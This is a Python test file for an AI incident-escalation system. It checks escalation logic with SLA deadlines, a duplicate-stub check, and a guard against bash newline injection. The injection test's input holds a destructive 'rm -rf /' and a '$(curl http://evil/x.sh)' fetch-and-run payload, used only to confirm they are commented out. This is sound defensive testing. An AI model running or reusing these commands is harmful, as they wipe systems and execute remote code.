import asyncio
import os
import sys
from datetime import datetime, timedelta, timezone

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)
AI_CORE = os.path.join(ROOT, "04_otak_ai_python")
for sub in (
    "",
    "1_aturan_dan_validasi_atoms",
    "2_penghubung_ai_molecules",
    "3_fitur_ai_organisms/pencarian_pengetahuan_rag",
    "3_fitur_ai_organisms/pengawas_aturan_dan_hakim_ai",
    "3_fitur_ai_organisms/pembelajaran_mandiri",
):
    p = os.path.join(AI_CORE, sub) if sub else AI_CORE
    if p not in sys.path:
        sys.path.insert(0, p)

from engines.escalation_engine import AutoEscalationEngine
from knowledge.knowledge_auto_builder import _resolve_bash_command


def test_p22_escalation_engine_single_elif_and_tz_aware_deadline():
    engine = AutoEscalationEngine()
    calls = []

    async def fake_escalate(*args, **kwargs):
        calls.append(kwargs)

    engine._escalate = fake_escalate
    engine._find_available_operator = lambda *a, **kw: "OP-BACKUP"

    # 1. Timezone-aware SLA deadline in the past + age > 3600s -> fires ONLY ONE escalation (FORCE_CRITICAL)
    past_aware = datetime.now(timezone.utc) - timedelta(minutes=10)
    fired = asyncio.run(engine._evaluate_incident(
        conn=None, inc_id=501, site_id="SITE-A", pc_name="PC-01",
        severity="HIGH", status="OPEN", owner_id="OP-1", esc_level=0,
        created_at=datetime.now(timezone.utc) - timedelta(hours=2),
        acked_at=None, sla_deadline=past_aware, age_sec=7200,
    ))
    assert fired is True
    assert len(calls) == 1
    assert calls[0]["action"] == "FORCE_CRITICAL"
    assert calls[0]["new_level"] == 3

    # 2. Age > 3600s without SLA breach -> fires ONLY ONE escalation (ALERT_DASHBOARD, not L1+L2+L3)
    calls.clear()
    fired2 = asyncio.run(engine._evaluate_incident(
        conn=None, inc_id=502, site_id="SITE-A", pc_name="PC-02",
        severity="MEDIUM", status="OPEN", owner_id="OP-1", esc_level=0,
        created_at=datetime.now(timezone.utc) - timedelta(hours=2),
        acked_at=None, sla_deadline=None, age_sec=4000,
    ))
    assert fired2 is True
    assert len(calls) == 1
    assert calls[0]["action"] == "ALERT_DASHBOARD"


def test_p22_knowledge_auto_builder_blocks_bash_newline_injection():
    injected = "check service\nrm -rf /\n$(curl http://evil/x.sh)"
    cmd = _resolve_bash_command("UNKNOWN_CUSTOM_INTENT", injected)
    for line in cmd.splitlines():
        assert line.startswith("# "), f"SECURITY REGRESSION (P2-2): uncommented executable line in bash fallback: {line!r}"


def test_p22_sop_clarity_synthesizer_has_no_duplicate_stub():
    path = os.path.join(
        AI_CORE,
        "3_fitur_ai_organisms",
        "pembelajaran_mandiri",
        "learning",
        "sop_clarity_synthesizer.py",
    )
    with open(path, "r", encoding="utf-8") as f:
        src = f.read()
    assert src.count("def run_clarity_synthesizer(") == 1
    assert "(Same ingestion logic as above)" not in src
